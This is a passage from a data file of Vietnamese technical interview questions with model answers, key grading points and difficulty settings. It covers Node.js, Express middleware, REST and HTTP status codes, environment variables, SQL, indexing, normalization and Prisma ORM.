- Có hệ sinh thái package khổng lồ qua **npm** (Node Package Manager).

**Phù hợp cho:** ứng dụng I/O-bound (nhiều request mạng, đọc/ghi file, gọi database) như REST API, real-time app (chat, notification). Không phải lựa chọn tối ưu nhất cho tác vụ CPU-bound nặng (tính toán phức tạp kéo dài) vì bản chất single-threaded.`,
            keyPoints: [
              'Định nghĩa đúng Node.js là runtime environment chạy JS ngoài trình duyệt',
              'Giải thích Node.js dựa trên V8 Engine + các API bổ sung cho backend',
              'Nhắc đến mô hình non-blocking, event-driven, single-threaded',
              'Nêu được Node.js phù hợp cho I/O-bound hơn CPU-bound',
            ],
              cueKeywords: ['V8 Engine', 'non-blocking I/O', 'npm'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['nodejs', 'event_loop', 'non_blocking'],
        questionText: 'Event loop của Node.js hoạt động thế nào để xử lý non-blocking I/O?',
          answerText: `**Bối cảnh:** Node.js chỉ có **một luồng chính (main thread)** để chạy JavaScript, nhưng vẫn xử lý được hàng ngàn request/tác vụ I/O (đọc file, query database, gọi API) đồng thời mà không bị "đơ" — nhờ mô hình non-blocking kết hợp Event Loop.

**Cơ chế hoạt động:**
1. Khi gặp một tác vụ I/O (ví dụ đọc file, query database), Node.js **không** chờ tác vụ đó hoàn thành ngay trên main thread — nó giao tác vụ này cho **libuv** (thư viện C++ xử lý I/O bất đồng bộ, sử dụng thread pool riêng ở background cho một số tác vụ như file system).
2. Main thread tiếp tục chạy các code khác ngay lập tức, không bị chặn (blocked) chờ đợi.
3. Khi tác vụ I/O hoàn thành, callback tương ứng được đưa vào các hàng đợi (queue) phù hợp.
4. Event Loop liên tục kiểm tra: nếu main thread (call stack) đang rảnh, nó sẽ lấy callback tiếp theo từ các queue này ra để thực thi, theo các "pha" (phase) có thứ tự ưu tiên riêng (timers, pending callbacks, poll, check...).

**Ví dụ minh họa lợi ích:**
\`\`\`javascript
fs.readFile('file.txt', (err, data) => {
  console.log('Đọc file xong');
});
console.log('Dòng này chạy trước'); // in ra trước vì readFile không blocking
\`\`\`

**Điểm cần lưu ý khi phỏng vấn:** nhấn mạnh rằng bản thân JavaScript chạy trên **một luồng duy nhất**, nhưng các tác vụ I/O nặng được **libuv** xử lý song song ở background (thread pool riêng cho một số API), Event Loop chỉ điều phối việc đưa kết quả trở lại main thread đúng lúc — đây là điểm khác với việc Node.js "đa luồng" theo nghĩa thông thường.`,
            keyPoints: [
              'Giải thích đúng Node.js chạy JS trên một luồng chính duy nhất',
              'Giải thích tác vụ I/O được giao cho libuv xử lý ở background, không chặn main thread',
              'Có ví dụ minh họa code non-blocking cụ thể',
              'Phân biệt được "single-threaded JS" với việc I/O vẫn được xử lý song song nhờ libuv',
            ],
              cueKeywords: ['libuv', 'thread pool', 'non-blocking'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['nodejs', 'middleware', 'express'],
        questionText: 'Middleware trong Express (hoặc API route nói chung) hoạt động như thế nào?',
          answerText: `**Định nghĩa:**

Middleware là một hàm đứng "ở giữa" (middle) request và response, có quyền: xem/chỉnh sửa request, chạy logic phụ trợ (log, xác thực, validate), rồi quyết định chuyển tiếp request cho middleware/handler tiếp theo hoặc dừng lại trả response luôn.

**Cấu trúc điển hình (Express):**
\`\`\`javascript
function loggerMiddleware(req, res, next) {
  console.log(\`\${req.method} \${req.url}\`);
  next(); // bắt buộc gọi next() để chuyển sang middleware/handler kế tiếp
}

app.use(loggerMiddleware);
app.get('/users', authMiddleware, getUsersHandler);
\`\`\`
- Nếu middleware **không gọi \`next()\`** và cũng không tự trả response, request sẽ bị "treo" mãi mãi (không bao giờ có response trả về).

**Các loại middleware phổ biến:**
- **Logging:** ghi lại thông tin mỗi request.
- **Authentication/Authorization:** kiểm tra token/session, chặn request không hợp lệ trước khi vào tới business logic.
- **Validation:** kiểm tra dữ liệu đầu vào (body, query params) có đúng định dạng không.
- **Error handling:** middleware đặc biệt đặt ở cuối cùng để bắt và xử lý lỗi tập trung cho toàn bộ ứng dụng.

**Đặc điểm quan trọng:** middleware chạy theo **thứ tự khai báo** (tuần tự), tạo thành một "chuỗi xử lý" (pipeline) — mỗi middleware chỉ nên đảm nhiệm một trách nhiệm rõ ràng (single responsibility), giúp dễ tái sử dụng và kiểm thử.`,
            keyPoints: [
              'Giải thích đúng middleware là hàm trung gian xử lý request/response',
              'Có ví dụ code minh họa cấu trúc middleware và next()',
              'Nêu được các loại middleware phổ biến (logging, auth, validation)',
              'Nhắc đến thứ tự chạy tuần tự và nguyên tắc single responsibility',
            ],
              cueKeywords: ['next()', 'pipeline xử lý', 'single responsibility'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['rest_api', 'http_methods'],
        questionText: 'REST API là gì? Các HTTP method (GET/POST/PUT/DELETE/PATCH) dùng khi nào?',
          answerText: `**REST API là gì:**

REST (Representational State Transfer) là một kiểu kiến trúc (architectural style) để thiết kế API, dựa trên việc thao tác với **tài nguyên (resource)** thông qua các phương thức HTTP chuẩn, mỗi tài nguyên được định danh bằng một URL riêng.

**Các HTTP method chính và mục đích sử dụng:**

- **GET:** lấy dữ liệu, **không** làm thay đổi trạng thái server (an toàn để gọi lại nhiều lần). Ví dụ: \`GET /users/1\` lấy thông tin user id=1.
- **POST:** tạo mới một tài nguyên. Ví dụ: \`POST /users\` với body chứa dữ liệu user mới.
- **PUT:** cập nhật **toàn bộ** tài nguyên (thay thế hoàn toàn dữ liệu cũ bằng dữ liệu mới truyền lên).
- **PATCH:** cập nhật **một phần** tài nguyên (chỉ thay đổi những trường được truyền lên, giữ nguyên các trường khác).
- **DELETE:** xóa tài nguyên. Ví dụ: \`DELETE /users/1\`.

**Nguyên tắc thiết kế REST tốt:**
- URL nên đại diện cho **danh từ** (tài nguyên), không phải hành động: \`GET /users\` (đúng) thay vì \`GET /getUsers\` (sai theo chuẩn REST).
- Dùng đúng HTTP status code để phản ánh kết quả (xem câu hỏi về status code).
- **Idempotent** (gọi nhiều lần cho kết quả cuối cùng giống nhau) áp dụng cho GET, PUT, DELETE — nhưng POST thì **không** idempotent (gọi POST nhiều lần thường tạo ra nhiều bản ghi mới).`,
            keyPoints: [
              'Định nghĩa đúng REST là kiến trúc thao tác resource qua HTTP method',
              'Nêu đúng mục đích của cả 5 method GET/POST/PUT/PATCH/DELETE',
              'Phân biệt đúng PUT (thay thế toàn bộ) và PATCH (cập nhật một phần)',
              'Nhắc đến khái niệm idempotent và method nào idempotent/không',
            ],
              cueKeywords: ['resource', 'idempotent', 'PUT vs PATCH'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['http_status_code'],
        questionText: 'Các nhóm HTTP status code phổ biến (2xx, 3xx, 4xx, 5xx) có ý nghĩa gì?',
          answerText: `**Nguyên tắc chung:** chữ số đầu tiên của status code cho biết **nhóm ý nghĩa** của response, giúp client (frontend, mobile app) xử lý phù hợp mà không cần đọc nội dung chi tiết trước.

**2xx — Thành công (Success):**
- \`200 OK\`: request thành công (phổ biến nhất cho GET/PUT/PATCH).
- \`201 Created\`: tạo mới tài nguyên thành công (thường dùng cho POST).
- \`204 No Content\`: thành công nhưng không có nội dung trả về (thường dùng cho DELETE).

**3xx — Chuyển hướng (Redirection):**
- \`301 Moved Permanently\`: tài nguyên đã chuyển sang URL mới vĩnh viễn.
- \`304 Not Modified\`: dữ liệu chưa thay đổi, client dùng lại bản đã cache.

**4xx — Lỗi phía client (Client Error):**
- \`400 Bad Request\`: dữ liệu gửi lên không hợp lệ (sai định dạng, thiếu trường bắt buộc).
- \`401 Unauthorized\`: chưa xác thực (chưa đăng nhập hoặc token không hợp lệ).
- \`403 Forbidden\`: đã xác thực nhưng không có quyền truy cập tài nguyên đó.
- \`404 Not Found\`: không tìm thấy tài nguyên được yêu cầu.
- \`409 Conflict\`: xung đột dữ liệu (ví dụ: email đăng ký đã tồn tại).

**5xx — Lỗi phía server (Server Error):**
- \`500 Internal Server Error\`: lỗi chung, không xác định, thường do bug trong code server.
- \`503 Service Unavailable\`: server tạm thời không xử lý được (quá tải, đang bảo trì).

**Vì sao quan trọng:** trả đúng status code giúp frontend xử lý logic chính xác (ví dụ: 401 → redirect về trang login, 404 → hiện trang not-found) thay vì phải đoán qua nội dung message.`,
            keyPoints: [
              'Nêu đúng ý nghĩa tổng quát của từng nhóm 2xx/3xx/4xx/5xx',
              'Kể được ít nhất 3-4 status code cụ thể thường gặp và ý nghĩa',
              'Phân biệt được 401 (chưa xác thực) và 403 (không đủ quyền)',
              'Giải thích được vì sao trả đúng status code quan trọng với frontend',
            ],
              cueKeywords: ['401 vs 403', 'Client Error vs Server Error', 'status code'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['env_variables', 'security'],
        questionText: 'Biến môi trường (environment variables) dùng để làm gì? Vì sao không nên commit file .env?',
          answerText: `**Environment variables là gì:**

Là các biến cấu hình được lưu **bên ngoài code**, được đọc vào ứng dụng lúc chạy (runtime) — dùng để lưu những giá trị khác nhau tùy môi trường (development, staging, production) hoặc dữ liệu nhạy cảm không nên "hard-code" trực tiếp trong source code.

**Ví dụ thường thấy:**
\`\`\`
DATABASE_URL=postgresql://user:pass@localhost:5432/db
NEXTAUTH_SECRET=xxxxxxxx
API_KEY=xxxxxxxx
\`\`\`
Trong Node.js, các biến này thường được đọc qua \`process.env.TEN_BIEN\`, và file \`.env\` (kèm thư viện như \`dotenv\`) là nơi lưu chúng lúc phát triển local.

**Vì sao KHÔNG commit file .env lên Git:**
- File \`.env\` thường chứa **thông tin nhạy cảm**: mật khẩu database, secret key ký JWT, API key của bên thứ ba.
- Nếu commit lên Git (đặc biệt là repository public), bất kỳ ai cũng có thể đọc được các thông tin này — kể cả khi sau đó xóa đi, lịch sử Git (git history) vẫn còn lưu lại, kẻ xấu hoàn toàn có thể khai thác để chiếm quyền truy cập database, giả mạo token đăng nhập, hoặc lạm dụng API key gây tốn chi phí.

**Thực hành đúng:**
- Thêm \`.env\` vào file \`.gitignore\`.
- Chỉ commit file \`.env.example\` chứa **tên biến** (không có giá trị thật) để người khác biết cần khai báo những biến gì.
- Ở môi trường production, cấu hình biến môi trường trực tiếp trên nền tảng deploy (Vercel, server) thay vì đưa vào file trong code.`,
            keyPoints: [
              'Giải thích đúng chức năng của environment variables',
              'Nêu được ví dụ dữ liệu nhạy cảm thường lưu trong .env',
              'Giải thích rõ hậu quả nếu commit .env lên Git (lộ thông tin, còn lưu trong git history)',
              'Nêu đúng thực hành: .gitignore + .env.example',
            ],
              cueKeywords: ['.gitignore', 'process.env', 'thông tin nhạy cảm'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['error_handling', 'api_design'],
        questionText: 'Nên xử lý lỗi (error handling) trong một API như thế nào cho tốt?',
          answerText: `**Nguyên tắc chung:** API cần trả về lỗi theo một **định dạng nhất quán, dễ đoán**, kèm đúng HTTP status code, để client (frontend) có thể xử lý logic một cách đáng tin cậy thay vì phải "đoán" qua từng trường hợp.

**Các thực hành tốt:**

1. **Định dạng response lỗi nhất quán**, ví dụ:
\`\`\`json
{
  "error": {
    "code": "VALIDATION_ERROR",
    "message": "Email không hợp lệ",
    "field": "email"
  }
}
\`\`\`
2. **Trả đúng HTTP status code** tương ứng với loại lỗi (400 cho dữ liệu sai, 401 cho chưa xác thực, 404 cho không tìm thấy, 500 cho lỗi hệ thống) — không nên trả về 200 kèm nội dung báo lỗi trong body.
3. **Validate dữ liệu đầu vào sớm** (ngay ở tầng đầu request) trước khi chạm vào business logic hay database — tránh lỗi khó truy vết xảy ra sâu bên trong.
4. **Try/catch bao quanh các thao tác có thể lỗi** (gọi database, gọi API bên ngoài), và có **error handling middleware tập trung** ở cuối pipeline để bắt các lỗi chưa được xử lý, tránh làm crash toàn bộ server.
5. **Không lộ thông tin nhạy cảm trong message lỗi** trả về client (ví dụ: không nên trả nguyên câu lỗi SQL chi tiết ra ngoài — dễ bị kẻ xấu lợi dụng để dò cấu trúc database). Log chi tiết đầy đủ ở phía server, nhưng chỉ trả message an toàn, dễ hiểu cho client.
6. **Log lỗi đầy đủ ở server** (kèm thông tin request, stack trace) để phục vụ việc debug và giám sát (monitoring) sau này.`,
            keyPoints: [
              'Nêu được cần định dạng response lỗi nhất quán',
              'Nhắc đến việc trả đúng HTTP status code tương ứng loại lỗi',
              'Nêu được nguyên tắc validate sớm và error handling middleware tập trung',
              'Nhắc đến việc không lộ thông tin nhạy cảm (chi tiết lỗi hệ thống) ra client',
            ],
              cueKeywords: ['status code phù hợp', 'validate sớm', 'không lộ chi tiết lỗi'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'nodejs_backend',
      tags: ['rate_limiting', 'security', 'api_design'],
        questionText: 'Rate limiting là gì? Vì sao một API cần có rate limiting?',
          answerText: `**Định nghĩa:**

Rate limiting là kỹ thuật **giới hạn số lượng request** mà một client (thường xác định qua IP, user ID, hoặc API key) được phép gửi tới server trong một khoảng thời gian nhất định (ví dụ: tối đa 100 request/phút).

**Vì sao cần thiết:**
- **Chống lạm dụng/tấn công:** ngăn chặn brute-force (dò mật khẩu bằng cách thử liên tục), hạn chế tác động của DDoS ở mức ứng dụng.
- **Bảo vệ tài nguyên hệ thống:** tránh một client (cố ý hay vô tình do bug) gửi quá nhiều request khiến server quá tải, ảnh hưởng tới trải nghiệm của các user khác.
- **Kiểm soát chi phí:** với các API gọi tới dịch vụ bên thứ ba tính phí theo lượt gọi (ví dụ dịch vụ email, SMS, AI), rate limiting giúp tránh chi phí phát sinh ngoài kiểm soát.
- **Đảm bảo công bằng (fair usage):** trong hệ thống nhiều người dùng chia sẻ tài nguyên chung, ngăn một client "chiếm dụng" phần lớn tài nguyên server.

**Một số chiến lược triển khai phổ biến:**
- **Fixed Window:** đếm số request trong một khung thời gian cố định (ví dụ mỗi phút reset lại bộ đếm) — đơn giản nhưng có thể bị "lách" ở ranh giới giữa hai khung.
- **Sliding Window:** tính toán mượt hơn dựa trên khung thời gian trượt liên tục, tránh được nhược điểm của Fixed Window.
- **Token Bucket:** mỗi client có một "xô" chứa token, mỗi request tiêu tốn một token, token được nạp lại dần theo thời gian — cho phép xử lý được các đợt burst ngắn hạn hợp lý.

**Khi bị vượt giới hạn:** API thường trả về status code \`429 Too Many Requests\`, kèm header cho biết khi nào được thử lại.`,
            keyPoints: [
              'Giải thích đúng khái niệm rate limiting',
              'Nêu được ít nhất 2-3 lý do cần rate limiting (chống brute-force, bảo vệ tài nguyên, kiểm soát chi phí)',
              'Biết ít nhất một chiến lược triển khai (fixed window/sliding window/token bucket)',
              'Nhắc đến status code 429 khi vượt giới hạn',
            ],
              cueKeywords: ['429 Too Many Requests', 'brute-force', 'token bucket'],
                defaultTimeLimit: 120,
                  difficultyLevel: 'hard',
  },

// ---------- DATABASE / PRISMA (8 câu) ----------
{
  type: 'technical',
    topic: 'database',
      tags: ['sql', 'nosql', 'database_basics'],
        questionText: 'SQL là gì? Khác NoSQL ở điểm nào?',
          answerText: `**SQL (cơ sở dữ liệu quan hệ):**
- Dữ liệu được tổ chức thành các **bảng (table)** với cấu trúc cột (schema) **cố định, xác định trước**, các bảng có thể liên kết với nhau qua khóa ngoại (foreign key).
- Dùng ngôn ngữ truy vấn chuẩn **SQL** (Structured Query Language) để thao tác dữ liệu.
- Ví dụ: PostgreSQL, MySQL, SQL Server.
- Đặc điểm nổi bật: đảm bảo tính **ACID** (Atomicity, Consistency, Isolation, Durability) — rất phù hợp cho dữ liệu cần tính toàn vẹn, quan hệ chặt chẽ (giao dịch tài chính, đơn hàng, hệ thống có nhiều bảng liên kết nhau).

**NoSQL (cơ sở dữ liệu phi quan hệ):**
- Không bắt buộc schema cố định — mỗi bản ghi (document/row) có thể có cấu trúc khác nhau, linh hoạt hơn khi dữ liệu thay đổi cấu trúc thường xuyên.
- Có nhiều dạng: document-based (MongoDB), key-value (Redis), column-based (Cassandra), graph-based (Neo4j).
- Thường tối ưu cho khả năng **mở rộng theo chiều ngang (horizontal scaling)** dễ dàng hơn, phù hợp dữ liệu khối lượng rất lớn, tốc độ ghi cao.

**Khi nào chọn loại nào:**
- Dữ liệu có quan hệ rõ ràng, cần tính toàn vẹn cao (hệ thống quản lý, thương mại điện tử, ứng dụng như InterviewPrep Pro với User–Question–Progress liên kết chặt) → **SQL**.
- Dữ liệu cấu trúc linh hoạt, thay đổi thường xuyên, cần scale cực lớn (log, dữ liệu real-time, catalog sản phẩm đa dạng thuộc tính) → **NoSQL** thường phù hợp hơn.`,
            keyPoints: [
              'Giải thích đúng SQL dùng bảng với schema cố định, có quan hệ',
              'Giải thích đúng NoSQL linh hoạt, không schema cố định, nhiều dạng khác nhau',
              'Nhắc đến tính ACID của SQL',
              'Đưa ra được tình huống thực tế nên chọn loại nào',
            ],
              cueKeywords: ['ACID', 'schema cố định vs linh hoạt', 'horizontal scaling'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'database',
      tags: ['sql', 'join'],
        questionText: 'JOIN trong SQL dùng để làm gì? Có những loại JOIN chính nào?',
          answerText: `**Chức năng:**

\`JOIN\` dùng để **kết hợp dữ liệu từ hai (hoặc nhiều) bảng** dựa trên một điều kiện liên kết (thường là khóa ngoại), giúp lấy được dữ liệu liên quan nằm rải rác ở nhiều bảng chỉ trong một câu truy vấn duy nhất.

**Các loại JOIN chính:**

- **INNER JOIN:** chỉ trả về các dòng có dữ liệu **khớp ở cả hai bảng**. Đây là loại JOIN phổ biến nhất và cũng là mặc định nếu chỉ viết \`JOIN\`.
\`\`\`sql
SELECT u.name, o.total
FROM users u
INNER JOIN orders o ON u.id = o.user_id;
-- chỉ lấy user nào CÓ đơn hàng
\`\`\`

- **LEFT JOIN (LEFT OUTER JOIN):** trả về **toàn bộ** dòng từ bảng bên trái, kèm dữ liệu khớp từ bảng bên phải nếu có (nếu không khớp, các cột bên phải sẽ là \`NULL\`).
\`\`\`sql
SELECT u.name, o.total
FROM users u
LEFT JOIN orders o ON u.id = o.user_id;
-- lấy TẤT CẢ user, kể cả user chưa từng đặt đơn nào
\`\`\`

- **RIGHT JOIN:** ngược lại với LEFT JOIN — lấy toàn bộ dòng từ bảng bên phải.

- **FULL JOIN (FULL OUTER JOIN):** lấy toàn bộ dòng từ **cả hai bảng**, khớp được thì ghép, không khớp thì để \`NULL\` ở phía thiếu.

**Ví dụ liên hệ với dự án thực tế:** trong một ứng dụng SRS như InterviewPrep Pro, để lấy danh sách câu hỏi kèm tiến độ ôn tập của user, cần JOIN bảng \`Question\` với \`UserCardProgress\` — dùng LEFT JOIN để vẫn lấy được cả những câu hỏi user **chưa từng** ôn (chưa có progress record).`,
            keyPoints: [
              'Giải thích đúng chức năng chung của JOIN',
              'Phân biệt đúng INNER JOIN và LEFT JOIN qua ví dụ cụ thể',
              'Biết được RIGHT JOIN và FULL JOIN',
              'Liên hệ được với tình huống thực tế cần dùng JOIN',
            ],
              cueKeywords: ['INNER vs LEFT JOIN', 'khóa ngoại', 'kết hợp dữ liệu'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'database',
      tags: ['sql', 'index', 'performance'],
        questionText: 'Index trong database dùng để làm gì? Đánh đổi (trade-off) của nó là gì?',
          answerText: `**Chức năng:**

Index (chỉ mục) là một cấu trúc dữ liệu phụ trợ (thường dùng B-Tree hoặc Hash) giúp database **tìm kiếm dữ liệu nhanh hơn** trên một hoặc nhiều cột, thay vì phải quét tuần tự (full table scan) toàn bộ bảng để tìm dòng phù hợp.

**Ví von dễ hiểu:** giống mục lục ở cuối một cuốn sách — thay vì lật từng trang để tìm một từ khóa, ta tra mục lục để nhảy thẳng tới đúng trang cần tìm.

**Khi nào nên tạo index:**
- Các cột thường xuyên xuất hiện trong điều kiện \`WHERE\`, \`JOIN\`, \`ORDER BY\`.
- Ví dụ trong dự án InterviewPrep Pro: cột \`userId\` + \`nextReviewDate\` trong bảng \`UserCardProgress\` nên có index vì câu truy vấn "lấy thẻ cần ôn hôm nay của user" chạy rất thường xuyên.

**Đánh đổi (trade-off):**
- **Tốn thêm dung lượng lưu trữ:** mỗi index là một cấu trúc dữ liệu riêng, cần không gian lưu trữ bổ sung.
- **Làm chậm thao tác ghi (INSERT/UPDATE/DELETE):** mỗi khi dữ liệu thay đổi, tất cả index liên quan tới bảng đó cũng phải được cập nhật theo — càng nhiều index, thao tác ghi càng chậm.

**Kết luận:** index đánh đổi tốc độ ghi (write) lấy tốc độ đọc (read) — nên chỉ tạo index cho những cột **thực sự** được truy vấn thường xuyên, tránh tạo index tràn lan cho mọi cột.`,
            keyPoints: [
              'Giải thích đúng chức năng index giúp tìm kiếm nhanh hơn',
              'Có ví von hoặc ví dụ minh họa dễ hiểu (mục lục sách)',
              'Nêu được khi nào nên tạo index (cột trong WHERE/JOIN/ORDER BY)',
              'Giải thích đúng trade-off: tốn dung lượng, làm chậm thao tác ghi',
            ],
              cueKeywords: ['B-Tree', 'full table scan', 'trade-off đọc/ghi'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'database',
      tags: ['normalization', 'database_design'],
        questionText: 'Chuẩn hóa dữ liệu (normalization) trong thiết kế database là gì?',
          answerText: `**Định nghĩa:**

Chuẩn hóa (normalization) là quá trình tổ chức các bảng trong database sao cho **giảm thiểu dư thừa dữ liệu (redundancy)** và tránh các bất thường (anomaly) khi thêm/sửa/xóa dữ liệu — bằng cách chia nhỏ dữ liệu thành nhiều bảng có quan hệ với nhau thay vì gộp hết vào một bảng lớn.

**Vấn đề nếu KHÔNG chuẩn hóa (dữ liệu trùng lặp):**

Nếu một bảng \`Orders\` lưu luôn cả tên, email của khách hàng lặp lại ở mỗi đơn hàng, khi khách hàng đổi email, phải cập nhật ở **rất nhiều dòng** — dễ gây thiếu sót, dữ liệu không đồng nhất (inconsistency).

**Nguyên tắc cơ bản (các dạng chuẩn phổ biến, hiểu ở mức khái niệm):**
- **1NF (First Normal Form):** mỗi ô dữ liệu chỉ chứa một giá trị đơn (atomic), không nhét nhiều giá trị vào chung một cột.
- **2NF:** loại bỏ phụ thuộc một phần — mọi cột không phải khóa chính phải phụ thuộc vào **toàn bộ** khóa chính (áp dụng khi khóa chính gồm nhiều cột).
- **3NF:** loại bỏ phụ thuộc bắc cầu — cột không phải khóa chính không được phụ thuộc vào một cột không-khóa-chính khác.

**Ví dụ áp dụng thực tế:** thay vì lưu chung tên câu hỏi và thông tin tiến độ ôn tập vào một bảng, InterviewPrep Pro tách thành bảng \`Question\` (thông tin câu hỏi) riêng và \`UserCardProgress\` (tiến độ của từng user với từng câu hỏi) riêng, liên kết qua \`questionId\` — tránh lặp lại toàn bộ nội dung câu hỏi cho mỗi user.

**Lưu ý:** chuẩn hóa quá mức đôi khi khiến query phải JOIN nhiều bảng, ảnh hưởng hiệu năng đọc — trong thực tế đôi khi cố ý "phi chuẩn hóa" (denormalization) có kiểm soát để tối ưu tốc độ đọc cho các trường hợp cụ thể.`,
            keyPoints: [
              'Giải thích đúng mục đích chuẩn hóa: giảm dư thừa, tránh anomaly',
              'Đưa ra được ví dụ minh họa vấn đề khi không chuẩn hóa',
              'Có hiểu biết cơ bản về 1NF/2NF/3NF (không cần thuộc lòng chi tiết)',
              'Nhắc đến việc chuẩn hóa quá mức có thể ảnh hưởng hiệu năng, và khái niệm denormalization',
            ],
              cueKeywords: ['dư thừa dữ liệu', '1NF/2NF/3NF', 'denormalization'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'database',
      tags: ['prisma', 'orm'],
        questionText: 'Prisma ORM là gì? Ưu điểm so với viết SQL thuần?',
          answerText: `**Prisma là gì:**

Prisma là một **ORM (Object-Relational Mapping)** hiện đại cho Node.js/TypeScript, cho phép thao tác với database bằng code TypeScript/JavaScript thay vì viết trực tiếp câu lệnh SQL, đồng thời tự động sinh ra các kiểu dữ liệu (type) khớp chính xác với schema database.

**Ba thành phần chính:**
- **Prisma Schema (\`schema.prisma\`):** file định nghĩa models (bảng), quan hệ giữa chúng, dùng một cú pháp riêng dễ đọc.
- **Prisma Client:** thư viện được tự động sinh ra dựa trên schema, cung cấp API type-safe để query dữ liệu.
- **Prisma Migrate:** công cụ quản lý migration (thay đổi cấu trúc database theo thời gian một cách có kiểm soát).

**Ví dụ so sánh:**
\`\`\`typescript
// Với Prisma — type-safe, IDE tự động gợi ý
const user = await prisma.user.findUnique({
  where: { id: userId },
  include: { cardProgress: true },
});

// Tương đương SQL thuần
// SELECT * FROM "User" u LEFT JOIN "UserCardProgress" p ON u.id = p."userId" WHERE u.id = $1
\`\`\`

**Ưu điểm so với viết SQL thuần:**
- **Type-safe:** TypeScript biết chính xác kiểu dữ liệu trả về, tự động cảnh báo nếu gọi sai tên trường/bảng — bắt lỗi ngay lúc code thay vì chạy mới biết.
- **Tự động gợi ý (autocomplete)** tên bảng, tên trường, giảm lỗi gõ sai (typo).
- **Migration được quản lý có hệ thống**, dễ theo dõi lịch sử thay đổi schema qua các file migration, dễ đồng bộ giữa các thành viên trong team.
- **Code dễ đọc hơn** với dữ liệu quan hệ phức tạp, đặc biệt khi cần lấy dữ liệu lồng nhau qua \`include\`/\`select\`.

**Đánh đổi:** với các câu truy vấn cực kỳ phức tạp hoặc cần tối ưu hiệu năng ở mức rất sâu, đôi khi vẫn cần viết raw SQL (Prisma hỗ trợ \`$queryRaw\`) vì ORM không thể tối ưu bằng SQL viết tay cho mọi trường hợp.`,
            keyPoints: [
              'Định nghĩa đúng Prisma là ORM, giải thích ba thành phần chính',
              'Có ví dụ code minh họa Prisma Client',
              'Nêu được ưu điểm type-safe và autocomplete',
              'Nhắc đến lợi ích quản lý migration có hệ thống',
            ],
              cueKeywords: ['type-safe ORM', 'Prisma Client', 'migration'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'database',
      tags: ['prisma', 'relations'],
        questionText: 'Cách khai báo quan hệ one-to-many và many-to-many trong Prisma như thế nào?',
          answerText: `**One-to-many (một-nhiều):**

Ví dụ: một \`User\` có nhiều \`StudySession\`, nhưng mỗi \`StudySession\` chỉ thuộc về một \`User\`.

\`\`\`prisma
model User {
  id            String         @id @default(cuid())
  studySessions StudySession[] // phía "nhiều" — mảng
}

model StudySession {
  id     String @id @default(cuid())
  userId String
  user   User   @relation(fields: [userId], references: [id])
  // phía "một" — có trường userId làm khóa ngoại
}
\`\`\`
- Bên "nhiều" (\`StudySession\`) giữ khóa ngoại (\`userId\`) và khai báo \`@relation\`.
- Bên "một" (\`User\`) chỉ cần khai báo mảng kiểu \`StudySession[]\` để Prisma biết đây là quan hệ ngược lại.

**Many-to-many (nhiều-nhiều):**

Ví dụ: một \`Question\` có thể thuộc nhiều \`Tag\`, một \`Tag\` cũng có thể gắn với nhiều \`Question\`.

\`\`\`prisma
model Question {
  id   String @id @default(cuid())
  tags Tag[]  // Prisma tự tạo bảng trung gian ẩn
}

model Tag {
  id        String     @id @default(cuid())
  questions Question[]
}
\`\`\`
- Với quan hệ nhiều-nhiều đơn giản (không cần lưu thêm dữ liệu phụ), Prisma tự động tạo một **bảng trung gian ẩn** (implicit join table) phía sau, không cần khai báo thủ công.
- Nếu bảng trung gian cần lưu thêm dữ liệu riêng (ví dụ ngày gắn tag, người gắn), cần khai báo **bảng trung gian rõ ràng (explicit)** với hai quan hệ one-to-many kết hợp lại.

**Lưu ý khi trả lời:** nên nhấn mạnh nguyên tắc "bên giữ khóa ngoại là bên 'nhiều/một' trong quan hệ", đây là kiến thức nền tảng áp dụng chung cho mọi ORM, không riêng Prisma.`,
            keyPoints: [
              'Có ví dụ code khai báo one-to-many đúng cú pháp Prisma',
              'Có ví dụ code khai báo many-to-many đúng cú pháp Prisma',
              'Giải thích được implicit join table mà Prisma tự tạo cho many-to-many',
              'Biết khi nào cần bảng trung gian explicit (khi cần lưu thêm dữ liệu phụ)',
            ],
              cueKeywords: ['@relation', 'implicit join table', 'khóa ngoại'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'database',
      tags: ['prisma', 'migration'],
        questionText: 'Migration trong Prisma là gì? Vì sao cần dùng migration?',
          answerText: `**Định nghĩa:**

Migration là một tập hợp các thay đổi có kiểm soát đối với cấu trúc database (thêm/sửa/xóa bảng, cột, index...), được lưu lại thành các file có thứ tự thời gian rõ ràng — cho phép "tua tới" (apply) hoặc về mặt lý thuyết "tua lui" cấu trúc database qua từng phiên bản.

**Cách hoạt động trong Prisma:**
\`\`\`bash
npx prisma migrate dev --name add_streak_field
\`\`\`
- Prisma so sánh \`schema.prisma\` hiện tại với trạng thái database trước đó, tự động sinh ra file SQL migration tương ứng, đồng thời áp dụng thay đổi đó lên database.
- Mỗi migration được lưu thành một thư mục riêng trong \`prisma/migrations/\`, có thể xem lại chính xác SQL đã chạy.

**Vì sao cần dùng migration thay vì chỉnh database thủ công:**
- **Có lịch sử rõ ràng, có thể theo dõi:** biết chính xác database đã thay đổi những gì, theo thứ tự nào, ai thực hiện (qua Git history của các file migration).
